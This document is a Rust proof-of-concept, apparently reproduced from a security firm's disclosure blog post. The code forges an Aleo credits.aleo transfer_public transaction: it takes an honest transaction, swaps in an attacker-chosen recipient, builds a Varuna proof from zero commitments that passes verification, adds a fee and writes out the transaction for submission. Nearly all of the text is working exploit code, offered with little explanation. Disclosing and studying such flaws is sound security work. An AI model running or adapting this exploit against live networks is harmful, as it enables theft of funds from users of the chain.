Aleo PoC — forged credits.aleo transfer, verbatim from the write-up
https://verialabs.com/blog/forging-transactions-on-aleo/

This is a Rust test (run inside snarkOS) that builds a fake `credits.aleo::transfer_public` transaction: it
takes an honest transaction, rewrites the future output so the payment goes to the attacker, and forges the
Varuna proof itself (`forge_varuna_proof_concrete`) because the verifier squeezes the randomizers and
challenges before absorbing the witness.

There is no separate PoC in Veria Labs' public repos (checked every repo of `verialabs` and searched for
`SNARKOS_FORGE_CONTEXT` / `forge_credits_transfer_public_from_context`: no result); the code below is the
only published version, taken from the blog post.

Note: the blog renders every code line as its own paragraph, so the text carried spurious blank lines; those
blank lines were removed, the code itself is unchanged.
```rust
use super::*;
use console::{
    account::{Address, PrivateKey},
    network::{ConsensusVersion, FiatShamirParameters, Network, TestnetV0},
    program::{Argument, Future, Identifier, Literal, Plaintext, compute_function_id},
    types::{Field, U16},
};
use snarkvm_algorithms::{
    AlgebraicSponge,
    fft::EvaluationDomain,
    polycommit::{
        kzg10::{KZGCommitment, KZGProof},
        sonic_pc::{BatchLCProof, BatchProof, Evaluations as PCEvaluations, LabeledCommitment},
    },
    snark::varuna::{
        AHPForR1CS,
        CircuitId,
        Commitments,
        Evaluations as VarunaEvaluations,
        Proof as VarunaProof,
        VarunaHidingMode,
        VarunaSNARK,
        VarunaVersion,
        WitnessCommitments,
        prover,
        witness_label,
    },
    srs::UniversalVerifier,
};
use snarkvm_curves::{PairingEngine, ProjectiveCurve};
use snarkvm_fields::{One, Zero};
use snarkvm_ledger_block::{Execution, Output, Transaction, Transition};
use snarkvm_ledger_query::{Query, QueryTrait};
use snarkvm_ledger_store::ConsensusStore;
use snarkvm_synthesizer_process::{Process, execution_cost};
use snarkvm_synthesizer_program::StackTrait;
use snarkvm_synthesizer_snark::Proof;
use aleo_std::StorageMode;
use anyhow::{Context, Result, anyhow, ensure};
use itertools::Itertools;
use serde_json::Value as JsonValue;
use snarkvm_ledger_store::helpers::memory::{BlockMemory, ConsensusMemory};
use std::{
    collections::{BTreeMap, BTreeSet, HashMap},
    env, fs,
    ops::Deref,
    str::FromStr,
};
type CurrentNetwork = TestnetV0;
type LedgerType = ConsensusMemory<CurrentNetwork>;
type CurrentQuery = Query<CurrentNetwork, BlockMemory<CurrentNetwork>>;
type Pairing = <CurrentNetwork as console::prelude::Environment>::PairingCurve;
type Fr = <Pairing as PairingEngine>::Fr;
type G1 = <Pairing as PairingEngine>::G1Affine;
type G1Projective = <Pairing as PairingEngine>::G1Projective;
type Varuna = VarunaSNARK<Pairing, console::network::FiatShamir<CurrentNetwork>, VarunaHidingMode>;
#[test]
#[ignore = "run explicitly from scripts/submit_credits_tx.py via --rust-forger-cmd"]
fn forge_credits_transfer_public_from_context() -> Result<()> {
    let context_path = env::var("SNARKOS_FORGE_CONTEXT").context("SNARKOS_FORGE_CONTEXT is not set")?;
    let output_path = env::var("SNARKOS_FORGED_TX").context("SNARKOS_FORGED_TX is not set")?;
    let context: JsonValue = serde_json::from_str(&fs::read_to_string(&context_path)?)?;
    let endpoint = context_str(&context, "endpoint")?;
    let sender_private_key = PrivateKey::<CurrentNetwork>::from_str(context_str(&context, "sender_private_key")?)?;
    let sender_address = Address::<CurrentNetwork>::from_str(context_str(&context, "sender_address")?)?;
    let recipient_address = Address::<CurrentNetwork>::from_str(context_str(&context, "recipient_address")?)?;
    let amount = context
        .get("amount_microcredits")
        .and_then(JsonValue::as_u64)
        .ok_or_else(|| anyhow!("missing amount_microcredits"))?;
    let base_fee = context.get("base_fee_microcredits").and_then(JsonValue::as_u64).unwrap_or(100_000);
    ensure!(context_str(&context, "program")? == "credits.aleo", "only credits.aleo is supported");
    ensure!(context_str(&context, "function")? == "transfer_public", "only transfer_public is supported");
    let honest_tx_value = context.get("honest_tx").ok_or_else(|| anyhow!("missing honest_tx"))?.clone();
    let honest_transaction: Transaction<CurrentNetwork> = serde_json::from_value(honest_tx_value)?;
    let honest_execution =
        honest_transaction.execution().ok_or_else(|| anyhow!("honest_tx is not an execute transaction"))?;
    ensure!(honest_execution.len() == 1, "expected a single-transition credits.aleo execution");
    let original_transition = honest_execution.peek()?;
    ensure!(original_transition.program_id().to_string() == "credits.aleo");
    ensure!(original_transition.function_name().to_string() == "transfer_public");
    ensure!(original_transition.outputs().len() == 1, "expected exactly one future output");
    let process = Process::<CurrentNetwork>::load()?;
    let query = CurrentQuery::try_from(endpoint)?;
    let current_height = query.current_block_height()?;
    let consensus_version = CurrentNetwork::CONSENSUS_VERSION(current_height)?;
    let varuna_version = match (ConsensusVersion::V1..=ConsensusVersion::V3).contains(&consensus_version) {
        true => VarunaVersion::V1,
        false => VarunaVersion::V2,
    };
    println!(
        "endpoint height {current_height} resolved to {consensus_version:?}; forging execution proof with {varuna_version:?}"
    );
    let function_name = Identifier::<CurrentNetwork>::from_str("transfer_public")?;
    let network_id = U16::<CurrentNetwork>::new(CurrentNetwork::ID);
    let function_id = compute_function_id(&network_id, original_transition.program_id(), &function_name)?;
    let tampered_future = Future::<CurrentNetwork>::new(*original_transition.program_id(), function_name, vec![
        Argument::Plaintext(Plaintext::from(Literal::Address(recipient_address))),
        Argument::Plaintext(Plaintext::from(Literal::Address(sender_address))),
        Argument::Plaintext(Plaintext::from_str(&format!("{amount}u64"))?),
    ]);
    let mut preimage: Vec<Field<CurrentNetwork>> = Vec::new();
    preimage.push(function_id);
    preimage.extend(tampered_future.to_fields()?);
    preimage.push(*original_transition.tcm());
    preimage.push(Field::<CurrentNetwork>::from_u16(original_transition.inputs().len() as u16));
    let new_output_hash = CurrentNetwork::hash_psd8(&preimage)?;
    let mut tampered_outputs = original_transition.outputs().to_vec();
    tampered_outputs[0] = Output::Future(new_output_hash, Some(tampered_future));
    let tampered_transition = Transition::<CurrentNetwork>::new(
        *original_transition.program_id(),
        *original_transition.function_name(),
        original_transition.inputs().to_vec(),
        tampered_outputs,
        *original_transition.tpk(),
        *original_transition.tcm(),
        *original_transition.scm(),
    )?;
    let tampered_with_honest_proof = Execution::<CurrentNetwork>::from(
        std::iter::once(tampered_transition.clone()),
        honest_execution.global_state_root(),
        honest_execution.proof().cloned(),
    )?;
    let derived_inputs = transition_verifier_inputs(&process, &tampered_with_honest_proof, &network_id)?;
    let verifying_key = process
        .get_stack(tampered_transition.program_id())?
        .get_verifying_key(tampered_transition.function_name())?;
    let forged_varuna_proof = forge_varuna_proof_concrete(
        CurrentNetwork::varuna_universal_verifier(),
        CurrentNetwork::varuna_fs_parameters(),
        varuna_version,
        verifying_key.deref(),
        &derived_inputs,
    )?;
    let forged_execution = Execution::<CurrentNetwork>::from(
        std::iter::once(tampered_transition),
        honest_execution.global_state_root(),
        Some(Proof::<CurrentNetwork>::new(forged_varuna_proof)),
    )?;
    let store = ConsensusStore::<CurrentNetwork, LedgerType>::open(StorageMode::new_test(None))?;
    let vm = VM::<CurrentNetwork, LedgerType>::from(store)?;
    let (minimum_cost, _) = execution_cost(&process, &forged_execution, consensus_version)?;
    ensure!(
        base_fee >= minimum_cost,
        "base_fee_microcredits ({base_fee}) is below local minimum cost ({minimum_cost})"
    );
    println!("forged execution local minimum base fee: {minimum_cost} microcredits; paying {base_fee}");
    let execution_id = forged_execution.to_execution_id()?;
    let fee_authorization =
        vm.authorize_fee_public(&sender_private_key, base_fee, 0, execution_id, &mut TestRng::default())?;
    let forged_fee = vm.execute_fee_authorization(fee_authorization, Some(&query), &mut TestRng::default())?;
    let forged_transaction = Transaction::from_execution(forged_execution, Some(forged_fee))?;
    fs::write(&output_path, serde_json::to_string_pretty(&forged_transaction)? + "\n")?;
    println!(
        "wrote forged credits.aleo transaction {} to {}",
        forged_transaction.id(),
        output_path
    );
    Ok(())
}
fn context_str<'a>(context: &'a JsonValue, key: &str) -> Result<&'a str> {
    context.get(key).and_then(JsonValue::as_str).ok_or_else(|| anyhow!("missing string context key '{key}'"))
}
fn transition_verifier_inputs(
    process: &Process<CurrentNetwork>,
    execution: &Execution<CurrentNetwork>,
    network_id: &U16<CurrentNetwork>,
) -> Result<Vec<Fr>> {
    let call_graph = process.construct_call_graph(execution.transitions())?;
    let reverse_call_graph = Process::<CurrentNetwork>::reverse_call_graph(&call_graph);
    let mut transition_map = HashMap::new();
    for transition in execution.transitions() {
        let stack = process.get_stack(transition.program_id())?;
        let function = stack.get_function(transition.function_name())?;
        transition_map.insert(*transition.id(), (transition, function));
    }
    let mut function_id_cache = HashMap::new();
    let transition = execution.peek()?;
    let stack = process.get_stack(transition.program_id())?;
    let parent = reverse_call_graph.get(transition.id()).and_then(|tid| execution.get_program_id(tid));
    let program_checksum = match stack.program().contains_constructor() {
        true => Some(*stack.program_checksum_as_field()?),
        false => None,
    };
    process.to_transition_verifier_inputs(
        transition,
        parent,
        &call_graph,
        program_checksum,
        &transition_map,
        &mut function_id_cache,
        network_id,
    )
}
fn forge_varuna_proof_concrete(
    universal_verifier: &UniversalVerifier<Pairing>,
    fs_parameters: &FiatShamirParameters<CurrentNetwork>,
    varuna_version: VarunaVersion,
    verifying_key: &snarkvm_algorithms::snark::varuna::CircuitVerifyingKey<Pairing>,
    false_public_inputs: &[Fr],
) -> Result<VarunaProof<Pairing>> {
    let public_input_batch = [false_public_inputs.to_vec()];
    let mut vks_to_inputs =
        BTreeMap::<&snarkvm_algorithms::snark::varuna::CircuitVerifyingKey<Pairing>, &[Vec<Fr>]>::new();
    vks_to_inputs.insert(verifying_key, public_input_batch.as_slice());
    let zero_commitment = KZGCommitment::<Pairing>::empty();
    let batch_sizes = BTreeMap::from([(verifying_key.id, 1usize)]);
    let commitments = Commitments {
        witness_commitments: vec![WitnessCommitments { w: zero_commitment }],
        mask_poly: Some(zero_commitment),
        h_0: zero_commitment,
        g_1: zero_commitment,
        h_1: zero_commitment,
        g_a_commitments: vec![zero_commitment],
        g_b_commitments: vec![zero_commitment],
        g_c_commitments: vec![zero_commitment],
        h_2: zero_commitment,
    };
    let evaluations = VarunaEvaluations {
        g_1_eval: Fr::zero(),
        g_a_evals: vec![Fr::zero()],
        g_b_evals: vec![Fr::zero()],
        g_c_evals: vec![Fr::zero()],
    };
    let third_msg = prover::ThirdMessage {
        sums: vec![vec![prover::MatrixSums { sum_a: Fr::zero(), sum_b: Fr::zero(), sum_c: Fr::zero() }]],
    };
    let fourth_msg =
        prover::FourthMessage { sums: vec![prover::MatrixSums { sum_a: Fr::zero(), sum_b: Fr::zero(), sum_c: Fr::zero() }] };
    let placeholder_kzg = KZGProof::<Pairing> { w: G1::zero(), random_v: Some(Fr::zero()) };
    let empty_pc_proof = BatchLCProof { proof: BatchProof(vec![placeholder_kzg; 3]) };
    let mut forged_proof =
        VarunaProof::<Pairing>::new(batch_sizes.clone(), commitments, evaluations, third_msg, fourth_msg, empty_pc_proof)?;
    let mut max_num_constraints = 0;
    let mut max_num_variables = 0;
    let mut max_non_zero_domain = None;
    let mut public_inputs = BTreeMap::new();
    let mut padded_public_vec = Vec::with_capacity(vks_to_inputs.len());
    let mut inputs_and_batch_sizes = BTreeMap::new();
    let mut circuit_infos = BTreeMap::new();
    let mut circuit_ids = Vec::with_capacity(vks_to_inputs.len());
    for (&vk, &public_inputs_i) in vks_to_inputs.iter() {
        max_num_constraints = max_num_constraints.max(vk.circuit_info.num_constraints);
        max_num_variables = max_num_variables.max(vk.circuit_info.num_public_and_private_variables);
        let non_zero_domains =
            AHPForR1CS::<_, VarunaHidingMode>::cmp_non_zero_domains(&vk.circuit_info, max_non_zero_domain)?;
        max_non_zero_domain = non_zero_domains.max_non_zero_domain;
        let input_domain = EvaluationDomain::<Fr>::new(vk.circuit_info.num_public_inputs)
            .ok_or_else(|| anyhow!("input domain"))?;
        let (padded_public_inputs_i, parsed_public_inputs_i): (Vec<_>, Vec<_>) = public_inputs_i
            .iter()
            .map(|input| {
                let input_len = input.len().max(input_domain.size());
                let mut new_input = Vec::with_capacity(input_len);
                new_input.extend_from_slice(input);
                new_input.resize(input_len, Fr::zero());
                let unformatted = prover::ConstraintSystem::unformat_public_input(&new_input);
                (new_input, unformatted)
            })
            .unzip();
        public_inputs.insert(vk.id, parsed_public_inputs_i);
        padded_public_vec.push(padded_public_inputs_i);
        circuit_infos.insert(vk.id, &vk.circuit_info);
        circuit_ids.push(vk.id);
    }
    for (i, (vk, &batch_size)) in vks_to_inputs.keys().zip(batch_sizes.values()).enumerate() {
        inputs_and_batch_sizes.insert(vk.id, (batch_size, padded_public_vec[i].as_slice()));
    }
    let max_constraint_domain =
        EvaluationDomain::<Fr>::new(max_num_constraints).ok_or_else(|| anyhow!("constraint domain"))?;
    let max_variable_domain =
        EvaluationDomain::<Fr>::new(max_num_variables).ok_or_else(|| anyhow!("variable domain"))?;
    let max_non_zero_domain = max_non_zero_domain.ok_or_else(|| anyhow!("non-zero domain"))?;
    let comms = &forged_proof.commitments;
    let first_round_info = AHPForR1CS::<Fr, VarunaHidingMode>::first_round_polynomial_info(batch_sizes.iter());
    let mut first_comms_consumed = 0;
    let mut first_commitments = batch_sizes
        .iter()
        .flat_map(|(circuit_id, &batch_size)| {
            let first_comms = comms.witness_commitments[first_comms_consumed..][..batch_size]
                .iter()
                .enumerate()
                .map(|(j, w_comm)| {
                    LabeledCommitment::new_with_info(
                        &first_round_info[&witness_label(*circuit_id, "w", j)],
                        w_comm.w,
                    )
                });
            first_comms_consumed += batch_size;
            first_comms
        })
        .collect_vec();
    first_commitments.push(LabeledCommitment::new_with_info(
        first_round_info.get("mask_poly").ok_or_else(|| anyhow!("mask_poly info"))?,
        comms.mask_poly.ok_or_else(|| anyhow!("mask_poly comm"))?,
    ));
    let second_round_info = AHPForR1CS::<Fr, VarunaHidingMode>::second_round_polynomial_info();
    let second_commitments = [LabeledCommitment::new_with_info(&second_round_info["h_0"], comms.h_0)];
    let third_round_info = AHPForR1CS::<Fr, VarunaHidingMode>::third_round_polynomial_info(max_variable_domain.size());
    let third_commitments = [
        LabeledCommitment::new_with_info(&third_round_info["g_1"], comms.g_1),
        LabeledCommitment::new_with_info(&third_round_info["h_1"], comms.h_1),
    ];
    let fourth_round_info =
        AHPForR1CS::<Fr, VarunaHidingMode>::fourth_round_polynomial_info(circuit_infos.clone().into_iter());
    let fourth_commitments = comms
        .g_a_commitments
        .iter()
        .zip_eq(comms.g_b_commitments.iter())
        .zip_eq(comms.g_c_commitments.iter())
        .zip_eq(circuit_ids.iter())
        .flat_map(|(((g_a, g_b), g_c), circuit_id)| {
            [
                LabeledCommitment::new_with_info(&fourth_round_info[&witness_label(*circuit_id, "g_a", 0)], *g_a),
                LabeledCommitment::new_with_info(&fourth_round_info[&witness_label(*circuit_id, "g_b", 0)], *g_b),
                LabeledCommitment::new_with_info(&fourth_round_info[&witness_label(*circuit_id, "g_c", 0)], *g_c),
            ]
        })
        .collect_vec();
    let fifth_round_info = AHPForR1CS::<Fr, VarunaHidingMode>::fifth_round_polynomial_info();
    let fifth_commitments = [LabeledCommitment::new_with_info(&fifth_round_info["h_2"], comms.h_2)];
    let circuit_commitments = vks_to_inputs.keys().map(|vk| vk.circuit_commitments.as_slice());
    let mut sponge = Varuna::init_sponge(fs_parameters, &inputs_and_batch_sizes, circuit_commitments.clone());
    Varuna::absorb_labeled(&first_commitments, &mut sponge);
    let (_, verifier_state) = AHPForR1CS::<_, VarunaHidingMode>::verifier_first_round(
        &batch_sizes,
        &circuit_infos,
        max_constraint_domain,
        max_variable_domain,
        max_non_zero_domain,
        &mut sponge,
    )?;
    Varuna::absorb_labeled(&second_commitments, &mut sponge);
    let (_, verifier_state) =
        AHPForR1CS::<_, VarunaHidingMode>::verifier_second_round(verifier_state, &mut sponge, varuna_version)?;
    let verifier_state = match varuna_version {
        VarunaVersion::V1 => verifier_state,
        VarunaVersion::V2 => {
            Varuna::absorb_sums(&forged_proof.third_msg.sums.clone().into_iter().flatten().collect_vec(), &mut sponge);
            let (_, verifier_state) = AHPForR1CS::<_, VarunaHidingMode>::verifier_prepare_third_round(
                verifier_state,
                &batch_sizes,
                &circuit_infos,
                &mut sponge,
            )?;
            verifier_state
        }
    };
    match varuna_version {
        VarunaVersion::V1 => Varuna::absorb_labeled_with_sums(
            &third_commitments,
            &forged_proof.third_msg.sums.clone().into_iter().flatten().collect_vec(),
            &mut sponge,
        ),
        VarunaVersion::V2 => Varuna::absorb_labeled(&third_commitments, &mut sponge),
    }
    let (_, verifier_state) = AHPForR1CS::<_, VarunaHidingMode>::verifier_third_round(verifier_state, &mut sponge)?;
    Varuna::absorb_labeled_with_sums(&fourth_commitments, &forged_proof.fourth_msg.sums, &mut sponge);
    let (_, verifier_state) = AHPForR1CS::<_, VarunaHidingMode>::verifier_fourth_round(verifier_state, &mut sponge)?;
    Varuna::absorb_labeled(&fifth_commitments, &mut sponge);
    let verifier_state = AHPForR1CS::<_, VarunaHidingMode>::verifier_fifth_round(verifier_state, &mut sponge)?;
    let (query_set, verifier_state) = AHPForR1CS::<_, VarunaHidingMode>::verifier_query_set(verifier_state);
    sponge.absorb_nonnative_field_elements(forged_proof.evaluations.to_field_elements());
    let mut evaluations = PCEvaluations::new();
    let mut current_circuit_id = String::new();
    let mut circuit_index: i64 = -1;
    let query_set = query_set.to_set();
    for (label, (_point_name, q)) in &query_set {
        if AHPForR1CS::<Fr, VarunaHidingMode>::LC_WITH_ZERO_EVAL.contains(&label.as_ref()) {
            evaluations.insert((label.clone(), *q), Fr::zero());
        } else {
            if label != "g_1" {
                let circuit_id = CircuitId::from_witness_label(label).to_string();
                if circuit_id != current_circuit_id {
                    circuit_index += 1;
                    current_circuit_id = circuit_id;
                }
            }
            let eval = forged_proof
                .evaluations
                .get(circuit_index as usize, label)
                .ok_or_else(|| anyhow!("missing eval for {label}"))?;
            evaluations.insert((label.clone(), *q), eval);
        }
    }
    let lc_s = AHPForR1CS::<_, VarunaHidingMode>::construct_linear_combinations(
        &public_inputs,
        &evaluations,
        &forged_proof.third_msg,
        &forged_proof.fourth_msg,
        &verifier_state,
        varuna_version,
    )?;
    let commitments_vec: Vec<_> = circuit_commitments
        .into_iter()
        .flatten()
        .zip_eq(AHPForR1CS::<Fr, VarunaHidingMode>::index_polynomial_info(circuit_ids.iter()).values())
        .map(|(c, info)| LabeledCommitment::new_with_info(info, *c))
        .chain(first_commitments)
        .chain(second_commitments)
        .chain(third_commitments)
        .chain(fourth_commitments)
        .chain(fifth_commitments)
        .collect();
    let label_comm_map = commitments_vec.iter().map(|c| (c.label(), c)).collect::<BTreeMap<_, _>>();
    let mut pc_evaluations = evaluations.clone();
    let mut lc_commitments: Vec<LabeledCommitment<KZGCommitment<Pairing>>> = Vec::new();
    for lc in lc_s.values() {
        let lc_label = lc.label().to_string();
        let num_polys = lc.len();
        let mut degree_bound = None;
        let mut coeffs_and_comms: Vec<(Fr, KZGCommitment<Pairing>)> = Vec::new();
        for (coeff, term) in lc.iter() {
            if term.is_one() {
                for ((label, _), eval) in pc_evaluations.iter_mut() {
                    if label == &lc_label {
                        *eval -= coeff;
                    }
                }
            } else {
                let label: &String = term.try_into().map_err(|_| anyhow!("LC term try_into"))?;
                let cur_comm = label_comm_map[label as &str];
                if cur_comm.degree_bound().is_some() {
                    ensure!(num_polys == 1);
                    ensure!(coeff.is_one());
                    degree_bound = cur_comm.degree_bound();
                }
                coeffs_and_comms.push((*coeff, *cur_comm.commitment()));
            }
        }
        let combined: G1Projective = coeffs_and_comms.into_iter().map(|(coeff, comm)| comm.0 * coeff).sum();
        lc_commitments.push(LabeledCommitment::new(lc_label, KZGCommitment(combined.to_affine()), degree_bound));
    }
    let lc_commitments: BTreeMap<String, &LabeledCommitment<KZGCommitment<Pairing>>> =
        lc_commitments.iter().map(|c| (c.label().to_owned(), c)).collect();
    let mut challenge_sponge = sponge;
    let mut query_to_labels_map: BTreeMap<String, (Fr, BTreeSet<String>)> = BTreeMap::new();
    for (label, (point_name, point)) in query_set.iter() {
        let labels = query_to_labels_map.entry(point_name.clone()).or_insert((*point, BTreeSet::new()));
        labels.1.insert(label.clone());
    }
    ensure!(query_to_labels_map.len() == 3, "expected 3 query points (alpha, beta, gamma)");
    let mut combined_commitment = G1Projective::zero();
    let mut combined_value = Fr::zero();
    let mut randomizer = Fr::one();
    let mut query_data = Vec::with_capacity(query_to_labels_map.len());
    for (_point_name, (point, labels)) in query_to_labels_map {
        for label in labels {
            let challenge = challenge_sponge.squeeze_short_nonnative_field_element::<Fr>();
            let commitment = lc_commitments[&label];
            let value = pc_evaluations[&(label, point)];
            let coeff = randomizer * challenge;
            if commitment.degree_bound().is_some() {
                ensure!(commitment.commitment().0.is_zero());
            } else {
                combined_commitment += commitment.commitment().0 * coeff;
                combined_value += value * coeff;
            }
        }
        query_data.push((randomizer, point));
        randomizer = challenge_sponge.squeeze_short_nonnative_field_element::<Fr>();
    }
    let (r_0, z_0) = query_data[0];
    let (r_1, z_1) = query_data[1];
    ensure!(z_0 != z_1);
    let target = universal_verifier.vk.g * combined_value - combined_commitment;
    let witness_0 = target * (r_0 * (z_0 - z_1)).inverse().ok_or_else(|| anyhow!("singular query points"))?;
    let witness_1 = -witness_0 * (r_0 / r_1);
    let witness_2 = G1Projective::zero();
    let make_kzg = |w: G1Projective| KZGProof::<Pairing> { w: w.to_affine(), random_v: Some(Fr::zero()) };
    forged_proof.pc_proof =
        BatchLCProof { proof: BatchProof(vec![make_kzg(witness_0), make_kzg(witness_1), make_kzg(witness_2)]) };
    Ok(forged_proof)
}
```
